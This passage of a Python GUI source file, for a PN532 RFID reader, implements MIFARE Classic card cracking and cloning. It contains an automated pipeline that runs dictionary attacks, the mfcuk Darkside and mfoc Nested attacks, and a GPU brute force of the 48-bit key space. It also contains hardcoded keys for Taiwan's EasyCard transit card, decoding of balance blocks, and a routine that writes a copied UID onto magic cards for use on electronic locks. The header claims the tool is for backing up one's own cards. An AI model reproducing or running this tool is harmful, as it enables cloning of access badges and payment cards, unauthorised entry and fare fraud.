# -*- coding: utf-8 -*-
"""
main.py — PCR532 IC 卡工具（繁體中文 GUI）
功能：連接讀卡機 / 偵測卡片 / 金鑰檢查 / 讀取備份 / 寫入複製
僅供備份自己擁有的卡片使用
"""
import sys, os, json, time, threading
from PySide6.QtWidgets import (
    QApplication, QMainWindow, QWidget, QVBoxLayout, QHBoxLayout, QGridLayout,
    QGroupBox, QLabel, QComboBox, QPushButton, QTableWidget, QTableWidgetItem,
    QTextEdit, QPlainTextEdit, QFileDialog, QMessageBox, QProgressBar, QCheckBox, QHeaderView,
    QAbstractItemView, QSplitter, QTabWidget, QLineEdit, QRadioButton, QInputDialog
)
from PySide6.QtCore import Qt, QThread, Signal, QMutex
from PySide6.QtGui import QColor, QFont, QPalette

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from pn532 import PN532, PN532Error
from mifare import (
    MifareCard, UltralightCard, build_keyset, load_dictionary, card_geometry,
    sector_first_block, sector_block_count, all_blocks
)
from gpu_crypto1 import (
    backend_info as gpu_backend_info,
    verify_keys as gpu_verify_keys,
    brute_range as gpu_brute_range,
)
import subprocess
import re

APP_DIR = os.path.dirname(os.path.abspath(__file__))
ENGINE_DIR = os.path.join(APP_DIR, "engines")

# 引擎輸出解析
RE_KEY12 = re.compile(r'(?i)key\s*(?:[ab])?\s*[:=]?\s*\[?([0-9a-f]{12})\]?')
RE_SECTOR_KEY = re.compile(r'(?i)Sector\s+(\d+)\s+-\s+Found\s+Key\s+([AB])\s*:?\s*\[?([0-9a-f]{12})')

def keys_from_dump(dump):
    """從 dump 的尾塊還原金鑰（mfoc 寫入的金鑰）"""
    sc = {1024: 16, 4096: 40}.get(len(dump), 16)
    kf = {}
    for s in range(sc):
        fb = sector_first_block(s)
        tb = fb + sector_block_count(s) - 1
        t = dump[tb*16:(tb+1)*16]
        ka = t[0:6] if len(t) == 16 else b"\x00"*6
        kb = t[10:16] if len(t) == 16 else b"\x00"*6
        kf[s] = {"A": ka if ka != b"\x00"*6 else None,
                 "B": kb if kb != b"\x00"*6 else None}
    return kf

def decode_value_block(b16):
    """MIFARE 價值塊解碼：回傳數值或 None"""
    import struct
    if len(b16) != 16: return None
    try:
        v1, v2, v3 = struct.unpack("<iii", bytes(b16[0:12]))
    except Exception:
        return None
    addr_ok = (b16[12] == (b16[13] ^ 0xFF) and b16[12] == b16[14]
               and b16[12] == (b16[15] ^ 0xFF))
    if v3 == v1 and v2 == ~v1 and addr_ok:
        return v1
    return None

ACCENT = "#3d7fd9"

QSS = f"""
QMainWindow {{ background: #1b1d21; }}
QWidget {{ color: #eaeef2; font-family: "Microsoft JhengHei UI"; font-size: 13px; }}
QGroupBox {{
    background: #24262b; border: 1px solid #3a3f47; border-radius: 8px;
    margin-top: 12px; padding: 10px 8px 8px 8px; font-weight: bold;
}}
QGroupBox::title {{
    subcontrol-origin: margin; left: 12px; padding: 0 6px;
    color: #7db8ff; background: #24262b; font-weight: bold;
}}
QPushButton {{
    background: #333944; border: 1px solid #454c58; border-radius: 6px;
    padding: 7px 14px; color: #f0f3f7;
}}
QPushButton:hover {{ background: #3e4552; border-color: #7db8ff; }}
QPushButton:pressed {{ background: #2b313b; }}
QPushButton:disabled {{ background: #2a2d33; color: #9aa2ad; border-color: #3a3f47; }}
QPushButton#primary {{ background: {ACCENT}; border: none; color: #ffffff; font-weight: bold; }}
QPushButton#primary:hover {{ background: #5b95f0; }}
QPushButton#primary:disabled {{ background: #2a3542; color: #8fa3b8; }}
QPushButton#danger  {{ background: #c05a45; border: none; color: #ffffff; font-weight: bold; }}
QPushButton#danger:hover {{ background: #d96c55; }}
QComboBox {{
    background: #333944; border: 1px solid #454c58; border-radius: 6px;
    padding: 5px 10px; color: #f0f3f7;
}}
QComboBox:hover {{ border-color: #7db8ff; }}
QComboBox QAbstractItemView {{
    background: #2b2f36; color: #f0f3f7;
    selection-background-color: {ACCENT}; selection-color: #ffffff;
    border: 1px solid #454c58; outline: none;
}}
QLineEdit {{
    background: #2b2f36; border: 1px solid #454c58; border-radius: 6px;
    padding: 5px 8px; color: #f0f3f7; selection-background-color: {ACCENT};
}}
QLineEdit:focus {{ border-color: #7db8ff; }}
QTableWidget {{
    background: #202226; alternate-background-color: #24262b;
    gridline-color: #34383f; border: 1px solid #33363d; border-radius: 6px;
    color: #eaeef2;
}}
QTableWidget::item:selected {{ background: {ACCENT}; color: #ffffff; }}
QHeaderView::section {{
    background: #2e323a; color: #e3e9f0; border: none; padding: 6px;
    border-right: 1px solid #3a3f47;
}}
QTextEdit, QPlainTextEdit {{
    background: #16181c; border: 1px solid #3a3f47; border-radius: 6px;
    font-family: Consolas, "Microsoft JhengHei UI"; font-size: 12.5px;
    color: #d9e8ff; selection-background-color: {ACCENT};
}}
QProgressBar {{
    background: #202226; border: 1px solid #3a3f47; border-radius: 6px;
    text-align: center; color: #ffffff; height: 18px; font-weight: bold;
}}
QProgressBar::chunk {{ background: {ACCENT}; border-radius: 5px; }}
QLabel#ok    {{ color: #7ce39a; font-weight: bold; }}
QLabel#bad   {{ color: #ff9184; font-weight: bold; }}
QLabel#big   {{ font-size: 17px; font-weight: bold; color: #ffffff; }}
QLabel#dim   {{ color: #c4ced8; }}
QCheckBox, QRadioButton {{ color: #eaeef2; spacing: 7px; }}
QCheckBox::indicator, QRadioButton::indicator {{ width: 15px; height: 15px; }}
QTabBar::tab {{
    background: #24262b; color: #c4ced8; padding: 8px 18px; margin-right: 2px;
    border-top-left-radius: 6px; border-top-right-radius: 6px;
}}
QTabBar::tab:selected {{ background: {ACCENT}; color: #ffffff; }}
QTabBar::tab:hover {{ background: #2e323a; color: #ffffff; }}
QTabWidget::pane {{ border: 1px solid #33363d; border-radius: 6px; }}
QMessageBox {{ background: #24262b; }}
QMessageBox QLabel {{ color: #eaeef2; }}
QToolTip {{ background: #2b2e34; color: #f0f3f7; border: 1px solid #7db8ff; padding: 4px; }}
QScrollBar:vertical {{ background: #202226; width: 12px; border-radius: 6px; margin: 2px; }}
QScrollBar::handle:vertical {{ background: #454c58; border-radius: 5px; min-height: 30px; }}
QScrollBar::handle:vertical:hover {{ background: #5a6370; }}
QScrollBar::add-line, QScrollBar::sub-line {{ height: 0; width: 0; }}
QScrollBar:horizontal {{ background: #202226; height: 12px; border-radius: 6px; margin: 2px; }}
QScrollBar::handle:horizontal {{ background: #454c58; border-radius: 5px; min-width: 30px; }}
"""


# ---------------- 背景工作執行緒 ----------------
class Worker(QThread):
    progress = Signal(int, int, str)     # done, total, message
    message  = Signal(str)
    result   = Signal(str, object)       # kind, payload

    def __init__(self, kind, ctx):
        super().__init__()
        self.kind = kind
        self.ctx = ctx
        self.stop_flag = ctx.get("stop_flag")

    def run(self):
        try:
            fn = getattr(self, f"do_{self.kind}")
            fn()
        except Exception as e:
            self.message.emit(f"✘ 錯誤：{e}")
            self.result.emit("error", str(e))

    # --- 偵測 ---
    def do_detect(self):
        card: MifareCard = self.ctx["card"]
        self.message.emit("偵測卡片中…請將卡片放上感應區")
        ok = card.detect(attempts=5)
        if not ok:
            self.result.emit("detect", None)
            return
        sc, bc = card.geometry
        type_name = {0x08: "MIFARE Classic 1K", 0x18: "MIFARE Classic 4K",
                     0x09: "MIFARE Mini", 0x00: "Ultralight/NTAG"}.get(card.sak,
                     f"SAK=0x{card.sak:02X}")
        self.message.emit(f"✔ 偵測到卡片 UID={card.uid.hex().upper()}  {type_name}")
        self.result.emit("detect", {"uid": card.uid, "atqa": card.atqa,
                                    "sak": card.sak, "sectors": sc, "blocks": bc,
                                    "type": type_name})

    # --- 金鑰檢查 ---
    def do_checkkeys(self):
        card: MifareCard = self.ctx["card"]
        keys = self.ctx["keys"]
        self.message.emit(f"金鑰檢查中…（{len(keys)} 組金鑰 × 全扇區；可按停止中斷）")
        def prog(done, total, sec_res):
            self.progress.emit(done, total, f"扇區 {done}/{total}")
        result = card.check_keys(keys, progress=prog, stop_flag=self.stop_flag)
        stopped = self.stop_flag is not None and self.stop_flag.is_set()
        n = sum(1 for v in result.values() if v["A"] or v["B"])
        for s, v in result.items():
            if v["A"]: self.message.emit(f"  扇區 {s:2d} KeyA = {v['A'].hex().upper()}")
            if v["B"]: self.message.emit(f"  扇區 {s:2d} KeyB = {v['B'].hex().upper()}")
        tail = "（已中斷）" if stopped else ""
        self.message.emit(f"金鑰檢查完成{tail}：{n}/{len(result)} 個扇區有已知金鑰")
        self.result.emit("keys", result)

    # --- 讀取 ---
    def do_read(self):
        card: MifareCard = self.ctx["card"]
        keys_found = self.ctx["keys_found"]
        dump, failed = card.read_card(
            keys_found,
            progress=lambda d, t, b, ok: self.progress.emit(d, t, f"塊 {b}"),
            stop_flag=self.stop_flag)
        if failed:
            self.message.emit(f"⚠ {len(failed)} 個區塊讀取失敗：{failed[:12]}")
        else:
            self.message.emit("✔ 全部區塊讀取成功")
        self.result.emit("dump", {"dump": dump, "failed": failed})

    # --- GPU 候選清單驗證 ---
    def do_gpuverify(self):
        keys_list = self.ctx["keys_list"]
        target = self.ctx["target"]
        in_words = self.ctx.get("in_words")
        self.message.emit(f"GPU 驗證 {len(keys_list):,} 筆候選金鑰…")
        mask, hits = gpu_verify_keys(keys_list, target, in_words)
        found = [keys_list[i] for i, m in enumerate(mask) if m]
        self.message.emit(f"驗證完成：{hits} 筆命中")
        self.result.emit("gpukeys", found)

    # --- GPU 範圍搜尋（分段 + 可停止） ---
    def do_gpubrute(self):
        start = self.ctx["start"]; count = self.ctx["count"]
        target = self.ctx["target"]; in_words = self.ctx.get("in_words")
        self.message.emit(f"GPU 搜尋：{start:#x} 起 {count:,} 把金鑰（分段執行）")
        def prog(done, total):
            if total >= 2 ** 40:
                msg = f"{done/2**40:.2f}T / {total/2**40:.2f}T"
            else:
                msg = f"{done:,} / {total:,}"
            self.progress.emit(done, total, msg)
        nf, fk = gpu_brute_range(start, count, target, in_words,
                                 max_found=64, progress=prog,
                                 stop_flag=self.stop_flag)
        if self.stop_flag is not None and self.stop_flag.is_set():
            self.message.emit("已由使用者停止")
        self.message.emit(f"搜尋結束：命中 {nf} 筆")
        self.result.emit("gpukeys", fk)

    # --- UID 複製（寫 UID 到空白魔術卡，不需來源卡金鑰/資料） ---
    def do_uidclone(self):
        card: MifareCard = self.ctx["card"]
        src_uid = bytes(self.ctx["src_uid"])
        sak = self.ctx.get("sak", 0x08)
        atqa = bytes(self.ctx.get("atqa", b"\x04\x00"))
        if not card.detect(attempts=5):
            self.result.emit("error", "偵測不到卡片——請把空白魔術卡放上感應區")
            return
        tgt = bytes(card.uid)
        if tgt == src_uid:
            self.message.emit("感應區上的卡 UID 與來源相同——這可能就是來源卡本身。")
            self.result.emit("error", "目標與來源相同，請換上空白魔術卡")
            return
        if len(src_uid) != 4:
            self.result.emit("error", "目前支援 4 byte UID（本卡為 %d byte）" % len(src_uid))
            return
        self.message.emit(f"目標卡 UID: {tgt.hex().upper()}，以出廠預設金鑰嘗試開鎖…")
        bcc = 0
        for b in src_uid: bcc ^= b
        blk = src_uid + bytes([bcc, sak]) + atqa[:2] + b"\x00" * 8
        self.message.emit(f"將寫入塊 0: {blk.hex(' ').upper()}")
        okkey = None
        for kt in ("A", "B"):
            if card.auth(0, kt, bytes.fromhex("FFFFFFFFFFFF")):
                okkey = kt; break
        if okkey is None:
            self.result.emit("error",
                "目標卡塊 0 認證失敗——這張卡不是出廠預設狀態。\n"
                "請確認是全新的 CUID/GEN2 魔術卡。")
            return
        if not card.write_block(0, blk):
            self.result.emit("error",
                "塊 0 寫入失敗——此卡不支援 UID 寫入。\n"
                "一般空白卡無法改 UID，需要 CUID/GEN2 魔術卡。")
            return
        rb = card.read_block(0)
        if rb != blk:
            self.result.emit("error", f"寫入後讀回不一致: {rb.hex(' ') if rb else '讀取失敗'}")
            return
        self.message.emit(f"UID 複製完成！{src_uid.hex().upper()} 已寫入並驗證。")
        self.message.emit("把卡片移開再重新放上（重新出場即套用新 UID），即可拿去電子鎖測試。")
        self.result.emit("uidclone", src_uid.hex().upper())

    # --- 引擎共用：mfcuk ---
    def _run_mfcuk(self, sector, s250, S250, device):
        """執行 mfcuk，回傳 (找到的金鑰清單, 是否被停止)"""
        env = os.environ.copy()
        env["LIBNFC_DEFAULT_DEVICE"] = f"pn532_uart:{device}:115200"
        cmd = [os.path.join(ENGINE_DIR, "mfcuk.exe"), "-C",
               "-R", str(sector), "-s", str(s250), "-S", str(S250)]
        self.message.emit(f"  指令: {' '.join(cmd)}")
        try:
            proc = subprocess.Popen(cmd, cwd=ENGINE_DIR, env=env,
                                    stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                    text=True, encoding="utf-8", errors="replace", bufsize=1)
        except Exception as e:
            self.message.emit(f"  無法啟動 mfcuk: {e}")
            return [], False
        self.proc = proc
        found = set()
        for line in proc.stdout:
            if self.stop_flag is not None and self.stop_flag.is_set():
                proc.kill(); self.message.emit("  已停止"); break
            line = line.rstrip()
            if line:
                self.message.emit("  " + line)
                for m in RE_KEY12.finditer(line):
                    found.add(m.group(1).upper())
        proc.wait(); self.proc = None
        return sorted(found), (self.stop_flag is not None and self.stop_flag.is_set())

    # --- 引擎共用：mfoc ---
    def _run_mfoc(self, known, outdump, device, dictfile=None):
        """執行 mfoc，回傳 (扇區金鑰 dict, 是否被停止)"""
        env = os.environ.copy()
        env["LIBNFC_DEFAULT_DEVICE"] = f"pn532_uart:{device}:115200"
        cmd = [os.path.join(ENGINE_DIR, "mfoc.exe"), "-k", known, "-O", outdump]
        if dictfile and os.path.exists(dictfile):
            cmd += ["-K", dictfile]
        self.message.emit(f"  指令: {' '.join(cmd)}")
        try:
            proc = subprocess.Popen(cmd, cwd=ENGINE_DIR, env=env,
                                    stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                    text=True, encoding="utf-8", errors="replace", bufsize=1)
        except Exception as e:
            self.message.emit(f"  無法啟動 mfoc: {e}")
            return {}, False
        self.proc = proc
        sector_keys = {}
        for line in proc.stdout:
            if self.stop_flag is not None and self.stop_flag.is_set():
                proc.kill(); self.message.emit("  已停止"); break
            line = line.rstrip()
            if line:
                self.message.emit("  " + line)
                m = RE_SECTOR_KEY.search(line)
                if m:
                    sec, kt, khex = int(m.group(1)), m.group(2).upper(), m.group(3).upper()
                    sector_keys.setdefault(sec, {"A": None, "B": None})[kt] = khex
        proc.wait(); self.proc = None
        return sector_keys, (self.stop_flag is not None and self.stop_flag.is_set())

    def do_eng_darkside(self):
        keys, _ = self._run_mfcuk(self.ctx.get("sector", 0), self.ctx.get("s250", 250),
                                  self.ctx.get("S250", 250), self.ctx.get("device", "COM3"))
        self.message.emit(f"mfcuk 結束：解析到 {len(keys)} 組金鑰")
        self.result.emit("enginekeys", {"sector": self.ctx.get("sector", 0), "keys": keys})

    def do_eng_nested(self):
        sk, _ = self._run_mfoc(self.ctx["known_key"], self.ctx["outdump"],
                               self.ctx.get("device", "COM3"), self.ctx.get("dictfile"))
        self.message.emit(f"mfoc 結束：解析到 {len(sk)} 個扇區的金鑰")
        self.result.emit("enginedump", {"outdump": self.ctx["outdump"], "sector_keys": sk})

    # --- 官方指令檯：vendor mfoc.exe 任意旗標 ---
    def do_vendor(self):
        device = self.ctx["device"]
        args = list(self.ctx["args"])
        label = self.ctx.get("label", "mfoc")
        env = os.environ.copy()
        env["LIBNFC_DEFAULT_DEVICE"] = f"pn532_uart:{device}:115200"
        cmd = [os.path.join(ENGINE_DIR, "mfoc.exe")] + args
        self.message.emit(f"  指令: {' '.join(cmd)}")
        try:
            proc = subprocess.Popen(cmd, cwd=ENGINE_DIR, env=env,
                                    stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                    text=True, encoding="utf-8", errors="replace", bufsize=1)
        except Exception as e:
            self.message.emit(f"  無法啟動 mfoc: {e}")
            self.result.emit("vendorcmd", {"label": label, "outdump": None})
            return
        self.proc = proc
        for line in proc.stdout:
            if self.stop_flag is not None and self.stop_flag.is_set():
                proc.kill(); self.message.emit("  已停止"); break
            line = line.rstrip()
            if line:
                self.message.emit("  " + line)
        proc.wait(); self.proc = None
        self.message.emit(f"  （程式結束，結束碼 {proc.returncode}）")
        self.result.emit("vendorcmd", {"label": label, "outdump": self.ctx.get("outdump")})

    # --- REVG 官方協議（ASCII 指令；呼叫端已釋放 COM） ---
    _REV_TMO = {"PCRPANDA?": 3.5, "IDENTIFY": 7.0, "OFFLINEREAD": 7.0,
                "PCRCLEAR": 2.0, "RESET": 2.0}

    def _rev_timeout(self, cmd):
        if cmd in self._REV_TMO:
            return self._REV_TMO[cmd]
        return self._REV_TMO.get(cmd.split("=", 1)[0], 1.0)

    def do_rev(self):
        import serial
        from revg import Rev
        device = self.ctx["device"]
        cmds = list(self.ctx["cmds"])
        ser = serial.Serial(device, 115200, timeout=0.05)
        try:
            rev = Rev(ser)
            out = []
            for c in cmds:
                self.message.emit(f"→ {c}")
                r = rev.exec(c, self._rev_timeout(c))
                if r is None:
                    out.append(f"{c}\n→ （無回應／逾時）")
                else:
                    body = r.msg if r.data == "<NO-DATA>" else f"{r.msg}\n{r.data}"
                    out.append(f"{c}\ncode={r.code}｜{body}")
            self.result.emit("revcmd", {"cmds": cmds, "text": "\n\n".join(out)})
        finally:
            try: ser.close()
            except Exception: pass

    def do_revdet(self):
        import serial
        from revg import Rev, det_report
        device = self.ctx["device"]
        ser = serial.Serial(device, 115200, timeout=0.05)
        try:
            rev = Rev(ser)
            self.message.emit("PCRDETECTION? 觸發 → XModem-128 接收中…")
            x = rev.download_det()
            if x.ok and x.data:
                report = det_report(x.data)
                path = os.path.join(APP_DIR, "pcr532_detection.bin")
                with open(path, "wb") as f:
                    f.write(x.data)
                self.message.emit(f"✔ {x.msg}，已存 {path}")
                self.result.emit("revdet", {"report": report, "saved": path, "msg": x.msg})
            else:
                self.message.emit(f"✘ {x.msg}")
                self.result.emit("revdet", {"report": None, "msg": x.msg})
        finally:
            try: ser.close()
            except Exception: pass

    # --- 全自動破解 ---
    def do_autopwn(self):
        self._autopwn_run()

    def do_easycard(self):
        """悠遊卡專用：社群金鑰優先 + 內容解讀（餘額區）"""
        EK = ["310D51E539CA", "2CCDA1358323", "03E0094CEDFE",
              "562E6EF73DB6", "F53E9F4114A9", "AD38C17DE7D2"]
        self.ctx.setdefault("priority_keys", EK)
        self.ctx.setdefault("label", "悠遊卡")
        self._autopwn_run()

    def _autopwn_run(self):
        device = self.ctx["device"]
        dictfile = self.ctx.get("dictfile")
        use_gpu = self.ctx.get("use_gpu", False)
        ks_t = self.ctx.get("ks_target"); ks_i = self.ctx.get("ks_in")
        outdump = self.ctx.get("outdump") or os.path.join(APP_DIR, "mfoc_dump.bin")
        stop = self.stop_flag
        def stopped(): return stop is not None and stop.is_set()
        stage_n = [0]
        def stage(name):
            stage_n[0] += 1
            self.message.emit(f"——【階段 {stage_n[0]}】{name}")

        # 階段 1: 連線 + 偵測
        stage("連線與偵測")
        card: MifareCard = self.ctx.get("card")
        if card is None or not getattr(card.p, "is_open", False):
            try:
                p = PN532(device, 115200); p.open()
                card = MifareCard(p)
            except Exception as e:
                self.result.emit("error", f"連線失敗: {e}"); return
        if not card.detect(attempts=5):
            self.result.emit("error", "偵測不到卡片"); return
        self.message.emit(f"  UID={card.uid.hex().upper()}  SAK=0x{card.sak:02X}")
        if card.sak not in (0x08, 0x18, 0x09):
            self.message.emit(f"  ⚠ SAK=0x{card.sak:02X} 非 MIFARE Classic——以下手段可能不適用")

        # 階段 1.5: 來源專屬金鑰優先檢查（悠遊卡社群金鑰等，秒級）
        pk = self.ctx.get("priority_keys") or []
        first_key = None
        if pk:
            stage(f"專屬金鑰優先檢查（{len(pk)} 組，秒級）")
            for k in pk:
                if stopped(): self.result.emit("autopwn", {"status": "stopped"}); return
                kb = bytes.fromhex(k)
                hit = "A" if card.auth(0, "A", kb) else ("B" if card.auth(0, "B", kb) else None)
                if hit:
                    first_key = k
                    self.message.emit(f"  ★ 命中！扇區 0 Key{hit} = {k.upper()} —— 直接進入 Nested")
                    break
            if not first_key:
                self.message.emit("  未命中（此卡不屬於已知批次金鑰）")

        # 階段 2: 核心快掃
        stage("核心金鑰快掃")
        core = build_keyset(uid=card.uid)
        res = card.check_keys(core, stop_flag=stop)
        if stopped(): self.result.emit("autopwn", {"status": "stopped"}); return
        known = {s: v for s, v in res.items() if v["A"] or v["B"]}
        for s in sorted(known):
            k = known[s]["A"] or known[s]["B"]
            self.message.emit(f"  扇區 {s:2d}: {k.hex().upper()}")

        # 階段 3: 完整字典
        if not known:
            stage("完整字典掃描")
            big = build_keyset(extra_dict=load_dictionary(dictfile) if dictfile else None,
                               uid=card.uid)
            self.message.emit(f"  字庫 {len(big)} 組（可隨時停止）")
            res = card.check_keys(big, stop_flag=stop)
            if stopped(): self.result.emit("autopwn", {"status": "stopped"}); return
            known = {s: v for s, v in res.items() if v["A"] or v["B"]}
            for s in sorted(known):
                k = known[s]["A"] or known[s]["B"]
                self.message.emit(f"  扇區 {s:2d}: {k.hex().upper()}")

        if not first_key:
            for s in sorted(known):
                if known[s]["A"]: first_key = known[s]["A"].hex(); break
                if known[s]["B"]: first_key = known[s]["B"].hex(); break

        # 引擎需獨佔埠——釋放
        self.message.emit("  （釋放 COM 埠給破解引擎）")
        try: card.p.close()
        except Exception: pass

        # 階段 4: Nested（有金鑰時）
        if first_key:
            stage(f"Nested（mfoc）使用金鑰 {first_key.upper()}")
            sk, _ = self._run_mfoc(first_key, outdump, device, dictfile)
            if os.path.exists(outdump):
                self.message.emit("  攻擊成功！dump 已產生，交回主視窗載入。")
                self.result.emit("enginedump", {"outdump": outdump, "sector_keys": sk,
                                "label": self.ctx.get("label")})
                return
            self.message.emit("  mfoc 未產生 dump。")
        # 階段 5: Darkside（無金鑰時）
        else:
            stage("Darkside（mfcuk）— 無金鑰破解嘗試")
            dkeys, _ = self._run_mfcuk(0, 250, 250, device)
            if stopped(): self.result.emit("autopwn", {"status": "stopped"}); return
            if dkeys:
                self.message.emit(f"  Darkside 得手 {dkeys[0]} → 接續 Nested 解全部…")
                sk, _ = self._run_mfoc(dkeys[0], outdump, device, dictfile)
                if os.path.exists(outdump):
                    self.message.emit("  攻擊成功！dump 已產生，交回主視窗載入。")
                    self.result.emit("enginedump", {"outdump": outdump, "sector_keys": sk,
                                "label": self.ctx.get("label")})
                    return
            else:
                self.message.emit("  Darkside 未成功（強化卡 / 新世代晶片 / 非弱 PRNG）。")

        if stopped(): self.result.emit("autopwn", {"status": "stopped"}); return

        # 階段 6: GPU（如啟用）
        if use_gpu and ks_t:
            stage("GPU 全空間搜尋（使用進階破解分頁的 keystream 資料）")
            self.message.emit("  2^48 全空間約 9-10 小時；可隨時停止。")
            nf, fk = gpu_brute_range(0, 2 ** 48, ks_t, in_words=ks_i, max_found=16,
                                     progress=lambda d, t: self.progress.emit(d, t, f"{d:,}"),
                                     stop_flag=stop)
            if fk:
                self.message.emit(f"  GPU 命中 {len(fk)} 筆: " +
                                  ", ".join(f"{x:012X}" for x in fk[:8]))
                self.result.emit("enginekeys", {"sector": None,
                                                "keys": [f"{x:012X}" for x in fk]})
                return
            self.message.emit("  GPU 搜尋未命中。")
        elif use_gpu:
            stage("GPU 階段")
            self.message.emit("  已啟用 GPU，但「進階破解」分頁尚無 keystream 資料。")
            self.message.emit("  全空間搜尋需要認證資料（PN532 無法擷取）——")
            self.message.emit("  建議 Proxmark3 / PN532Killer 取得後，於進階破解分頁輸入再執行。")

        self.message.emit("＝ 全自動破解結束：" +
                          ("已中斷" if stopped() else "此卡在現有手段下無法繼續（強化卡）"))
        self.result.emit("autopwn", {"status": "done"})

    # --- 寫入 ---
    def do_readultra(self):
        ultra: UltralightCard = self.ctx["ultra"]
        dump = ultra.read_all(
            progress=lambda d, t: self.progress.emit(d, t, f"頁 {d}"),
            stop_flag=self.stop_flag)
        if dump is None:
            self.message.emit("讀取失敗（非 NTAG/Ultralight 或通訊錯誤）")
            self.result.emit("error", "Ultralight 讀取失敗"); return
        self.message.emit(f"✔ 讀取完成：{len(dump)//4} 頁（{len(dump)} bytes）")
        self.result.emit("dump", {"dump": dump, "failed": []})

    # --- 寫入 Ultralight/NTAG ---
    def do_writeultra(self):
        ultra: UltralightCard = self.ctx["ultra"]
        dump = self.ctx["dump"]
        skip_uid = self.ctx.get("skip_uid", True)
        errors = ultra.write_all(
            dump, skip_uid=skip_uid,
            progress=lambda d, t: self.progress.emit(d, t, f"頁 {d}"),
            stop_flag=self.stop_flag)
        if errors:
            self.message.emit(f"✘ {len(errors)} 頁寫入失敗: {errors[:16]}")
        else:
            self.message.emit("✔ 全部頁面寫入完成")
        self.result.emit("write", {"errors": errors, "mismatch": []})

    # --- 寫入 ---
    def do_write(self):
        card: MifareCard = self.ctx["card"]
        dump = self.ctx["dump"]
        keys_found = self.ctx["keys_found"]
        inc0 = self.ctx.get("include_block0", False)
        if inc0:
            self.message.emit("嘗試寫入 UID 塊（僅魔術卡可成功）…")
        errors, mism = card.write_card(
            dump, keys_found, include_block0=inc0,
            progress=lambda d, t, b, ok: self.progress.emit(d, t, f"塊 {b}"),
            stop_flag=self.stop_flag)
        if errors:
            self.message.emit(f"✘ 寫入問題 {len(errors)} 項：{errors[:8]}")
        else:
            self.message.emit("✔ 寫入完成")
        if mism:
            self.message.emit(f"⚠ 驗證不一致區塊：{mism[:12]}")
        else:
            self.message.emit("✔ 驗證通過：寫入內容與來源一致")
        self.result.emit("write", {"errors": errors, "mismatch": mism})


# ---------------- 主視窗 ----------------
class MainWindow(QMainWindow):
    def __init__(self):
        super().__init__()
        self.pn532 = None
        self.card = None
        self.worker = None
        self.keys_found = {}
        self.dump = None
        self.dump_path = None
        self.stop_flag = None
        self.is_ultra = False
        self.mutex = QMutex()
        self.setWindowTitle("PCR532 雙頻卡工具（ID/IC）")
        self.resize(1060, 720)
        self._build_ui()
        self.log("歡迎使用。請連接讀卡機後按「連接」。\n僅供備份自己擁有的卡片使用。")

    # ---------- UI 建構 ----------
    def _build_ui(self):
        central = QWidget(); self.setCentralWidget(central)
        outer = QVBoxLayout(central); outer.setContentsMargins(4, 4, 4, 4)
        self.tabs = QTabWidget()
        outer.addWidget(self.tabs)
        page1 = QWidget()
        root = QVBoxLayout(page1); root.setSpacing(8)

        # --- 連接列 ---
        conn = QGroupBox("連接")
        cl = QHBoxLayout(conn)
        cl.addWidget(QLabel("序列埠"))
        self.combo_port = QComboBox(); self.combo_port.setMinimumWidth(120)
        cl.addWidget(self.combo_port)
        self.btn_refresh = QPushButton("重新整理")
        self.btn_refresh.clicked.connect(self.refresh_ports)
        cl.addWidget(self.btn_refresh)
        self.btn_connect = QPushButton("連接"); self.btn_connect.setObjectName("primary")
        self.btn_connect.clicked.connect(self.toggle_connect)
        cl.addWidget(self.btn_connect)
        self.lbl_dev = QLabel("未連接"); self.lbl_dev.setObjectName("dim")
        cl.addWidget(self.lbl_dev)
        cl.addStretch(1)
        root.addWidget(conn)

        # --- 主體分割 ---
        split = QSplitter(Qt.Horizontal); root.addWidget(split, 1)

        # 左：卡片資訊 + 操作
        left = QWidget(); lv = QVBoxLayout(left); lv.setSpacing(8)
        info = QGroupBox("卡片資訊"); ig = QGridLayout(info)
        self.lbl_uid   = self._big_label("—")
        self.lbl_type  = self._big_label("—")
        self.lbl_atqa  = self._dim_label("ATQA —")
        self.lbl_sak   = self._dim_label("SAK —")
        self.lbl_geo   = self._dim_label("—")
        ig.addWidget(QLabel("UID"), 0, 0); ig.addWidget(self.lbl_uid, 0, 1)
        ig.addWidget(QLabel("類型"), 1, 0); ig.addWidget(self.lbl_type, 1, 1)
        ig.addWidget(self.lbl_atqa, 2, 0, 1, 2)
        ig.addWidget(self.lbl_sak, 3, 0, 1, 2)
        ig.addWidget(self.lbl_geo, 4, 0, 1, 2)
        lv.addWidget(info)

        ops = QGroupBox("操作")
        og = QGridLayout(ops)
        self.btn_detect = QPushButton("偵測卡片"); self.btn_detect.clicked.connect(self.act_detect)
        self.btn_keys   = QPushButton("金鑰檢查（完整字典）"); self.btn_keys.clicked.connect(lambda: self.act_checkkeys(full=True))
        self.btn_read   = QPushButton("讀取卡片"); self.btn_read.setObjectName("primary")
        self.btn_read.clicked.connect(self.act_read)
        self.btn_save   = QPushButton("儲存 Dump"); self.btn_save.clicked.connect(self.act_save)
        self.btn_load   = QPushButton("載入 Dump"); self.btn_load.clicked.connect(self.act_load)
        self.btn_write  = QPushButton("寫入至空白卡"); self.btn_write.setObjectName("danger")
        self.btn_write.clicked.connect(self.act_write)
        self.chk_uid    = QCheckBox("寫入 UID 塊（僅魔術卡）")
        og.addWidget(self.btn_detect, 0, 0); og.addWidget(self.btn_keys, 0, 1)
        og.addWidget(self.btn_read, 1, 0); og.addWidget(self.btn_save, 1, 1)
        og.addWidget(self.btn_load, 2, 0); og.addWidget(self.btn_write, 2, 1)
        og.addWidget(self.chk_uid, 3, 0, 1, 2)
        self.btn_diff = QPushButton("比較 Dump（與已載入內容）")
        self.btn_diff.clicked.connect(self.act_diff)
        og.addWidget(self.btn_diff, 4, 0, 1, 2)
        lv.addWidget(ops)

        uidg = QGroupBox("UID 複製（電子鎖用：免讀取資料，只把 UID 寫到空白魔術卡）")
        ug = QGridLayout(uidg)
        self.txt_srcuid = QLineEdit()
        self.txt_srcuid.setPlaceholderText("來源 UID（8 位 hex，如 468CD1CB）")
        ug.addWidget(QLabel("來源 UID"), 0, 0); ug.addWidget(self.txt_srcuid, 0, 1)
        self.btn_uidclone = QPushButton("寫入到空白魔術卡")
        self.btn_uidclone.clicked.connect(self.act_uid_clone)
        ug.addWidget(self.btn_uidclone, 1, 0, 1, 2)
        lv.addWidget(uidg)

        barrow = QHBoxLayout()
